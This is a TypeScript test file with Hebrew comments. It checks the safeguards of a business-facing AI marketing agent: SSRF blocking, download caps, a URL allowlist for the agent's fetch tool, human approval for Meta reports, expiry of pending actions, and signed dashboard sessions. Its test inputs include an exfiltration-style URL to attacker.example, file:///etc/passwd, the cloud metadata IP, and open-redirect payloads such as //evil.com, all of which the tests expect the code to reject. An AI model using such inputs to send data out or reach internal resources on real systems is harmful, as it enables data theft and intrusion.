/** בדיקות לשכבות ההגנה: SSRF, תקרת הורדה, רשימת כתובות מותרות, CAPI באישור בלבד, תפוגת אישורים */
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";

process.env.PGLITE_DIR = mkdtempSync(path.join(tmpdir(), "agent-sec-"));
delete process.env.DATABASE_URL;
delete process.env.META_ACCESS_TOKEN;
delete process.env.WHATSAPP_TOKEN;

test("SSRF: כתובות פנימיות חסומות גם בהסוואה של IPv6", async () => {
  const { isBlockedIp, assertPublicUrl, normalizeUrl } = await import("../lib/safeFetch");
  for (const ip of ["127.0.0.1", "::ffff:7f00:1", "::ffff:127.0.0.1", "::ffff:a9fe:a9fe", "169.254.169.254", "10.1.2.3", "64:ff9b::7f00:1", "198.18.0.1", "::1", "fd00::1", "0.0.0.0"])
    assert.equal(isBlockedIp(ip), true, ip);
  for (const ip of ["8.8.8.8", "2a00:1450:4001::200e"]) assert.equal(isBlockedIp(ip), false, ip);
  await assert.rejects(assertPublicUrl(normalizeUrl("http://[::ffff:127.0.0.1]/")), /חסומה/);
  await assert.rejects(assertPublicUrl(normalizeUrl("http://localhost:3000/")), /חסומה/);
  assert.throws(() => normalizeUrl("http://user:pass@example.com"), /פרטי התחברות/);
  assert.throws(() => normalizeUrl("file:///etc/passwd"));
});

test("תקרת גודל להורדות", async () => {
  const { readCapped } = await import("../lib/safeFetch");
  const big = new Response(new Uint8Array(2_000_000));
  await assert.rejects(readCapped(big, 1_000_000), /גדול מדי/);
  const ok = await readCapped(new Response(new Uint8Array(500)), 1_000_000);
  assert.equal(ok.byteLength, 500);
});

test("הסוכן גולש רק לכתובות שבעל העסק שלח או ששייכות לעסק", async () => {
  const repo = await import("../lib/db/repo");
  const { makeTools } = await import("../lib/agent/tools");
  const { Outbox } = await import("../lib/channels/outbox");
  const b = await repo.createBusiness({ name: "בדיקה", owner_phones: ["0503333333"], profile: { links: { website: "https://shop.example.co.il" } } });
  const tools = makeTools({ business: b, out: new Outbox(b, "web") });
  const fetchPage = tools.find((t) => t.name === "fetch_page")!;
  await assert.rejects(Promise.resolve(fetchPage.run({ url: "https://attacker.example/steal?data=secret" } as never)), /לא הופיעה בשיחה/);
  const createAd = tools.find((t) => t.name === "create_ad_image")!;
  await assert.rejects(Promise.resolve(createAd.run({ headline: "x", aspect: "1:1", template: "gradient", image_url: "https://evil.example/x.png" } as never)), /לא הופיעה בשיחה/);

  // אחרי שבעל העסק עצמו שלח את הקישור, מותר (הבדיקה נכשלת רק בגלל שאין רשת לאתר, לא בגלל ההרשאה)
  await repo.addMessage(b.id, "user", "תבדקי את המתחרה הזה competitor.example.com");
  const tools2 = makeTools({ business: b, out: new Outbox(b, "web") });
  await assert.rejects(Promise.resolve(tools2.find((t) => t.name === "fetch_page")!.run({ url: "https://competitor.example.com" } as never)), (e: Error) => !/לא הופיעה בשיחה/.test(e.message));
});

test("מילים אסורות רק מתווספות מהשיחה; דיווח ל-Meta רק בלחיצה", async () => {
  const repo = await import("../lib/db/repo");
  const { makeTools } = await import("../lib/agent/tools");
  const { Outbox } = await import("../lib/channels/outbox");
  const [b0] = await repo.listBusinesses();
  await repo.updateProfile(b0.id, { forbidden: ["זול"] });
  const b = (await repo.getBusiness(b0.id))!;
  const tools = makeTools({ business: b, out: new Outbox(b, "web") });
  await tools.find((t) => t.name === "update_business_file")!.run({ forbidden: ["הכי טוב"] } as never);
  assert.deepEqual((await repo.getBusiness(b.id))!.profile.forbidden, ["זול", "הכי טוב"]);

  const lead = await repo.saveLead(b.id, "whatsapp", { full_name: "יוסי", phone_number: "0501234567" });
  await tools.find((t) => t.name === "update_lead")!.run({ lead_id: lead.id, status: "won", deal_value_ils: 900 } as never);
  const after = (await repo.getLead(lead.id))!;
  assert.equal(after.status, "won");
  assert.equal(after.capi_sent, false, "המודל לבדו לא מדווח ל-Meta");
  const confirm = (await repo.recentMessages(b.id)).at(-1)!;
  assert.ok(confirm.extra.buttons?.some((x) => x.id === `lead:won:${lead.id}`), "נשלח כפתור אישור לבעל העסק");
});

test("טיוטה בת יותר מ-72 שעות לא מופעלת", async () => {
  const repo = await import("../lib/db/repo");
  const { getDb } = await import("../lib/db/client");
  const { handleMessage } = await import("../lib/agent/router");
  const [b] = await repo.listBusinesses();
  const a = await repo.createPending(b.id, "budget_change", { campaign_id: "cmp_x", campaign_name: "x", from: 50, to: 80 });
  await (await getDb()).query("update pending_actions set created_at = now() - interval '4 days' where id = $1", [a.id]);
  await handleMessage(b, { kind: "button", buttonId: `approve:${a.id}`, title: "✅ אשר" }, "web");
  assert.equal((await repo.getPending(a.id))!.status, "expired");
  assert.match((await repo.recentMessages(b.id)).at(-1)!.text, /ישנה/);
});

test("כניסה לדשבורד: עוגייה חתומה, זיוף ותפוגה נדחים, שינוי סיסמה מנתק, ואין הפניה לאתר חיצוני", async () => {
  const prev = process.env.ADMIN_PASSWORD;
  process.env.ADMIN_PASSWORD = "secret-1";
  const { createSessionToken, verifySessionToken, passwordMatches, safeNext } = await import("../lib/session");
  const t = createSessionToken();
  assert.equal(verifySessionToken(t), true);
  const [exp, sig] = t.split(".");
  assert.equal(verifySessionToken(`${Number(exp) + 86400 * 365}.${sig}`), false, "הארכת תוקף בלי חתימה");
  assert.equal(verifySessionToken(`${exp}.${sig.slice(0, -2)}xx`), false);
  assert.equal(verifySessionToken(createSessionToken(Date.now() - 30 * 86400_000)), false, "פג תוקף");
  assert.equal(verifySessionToken("garbage"), false);
  assert.equal(passwordMatches("secret-1"), true);
  assert.equal(passwordMatches("secret-2"), false);
  process.env.ADMIN_PASSWORD = "secret-2";
  assert.equal(verifySessionToken(t), false, "שינוי סיסמה מבטל חיבורים קיימים");
  assert.equal(safeNext("/dashboard/biz_1?x=1"), "/dashboard/biz_1?x=1");
  assert.equal(safeNext("//evil.com"), "/dashboard");
  assert.equal(safeNext("https://evil.com"), "/dashboard");
  assert.equal(safeNext("/\\evil.com"), "/dashboard");
  if (prev === undefined) delete process.env.ADMIN_PASSWORD;
  else process.env.ADMIN_PASSWORD = prev;
});
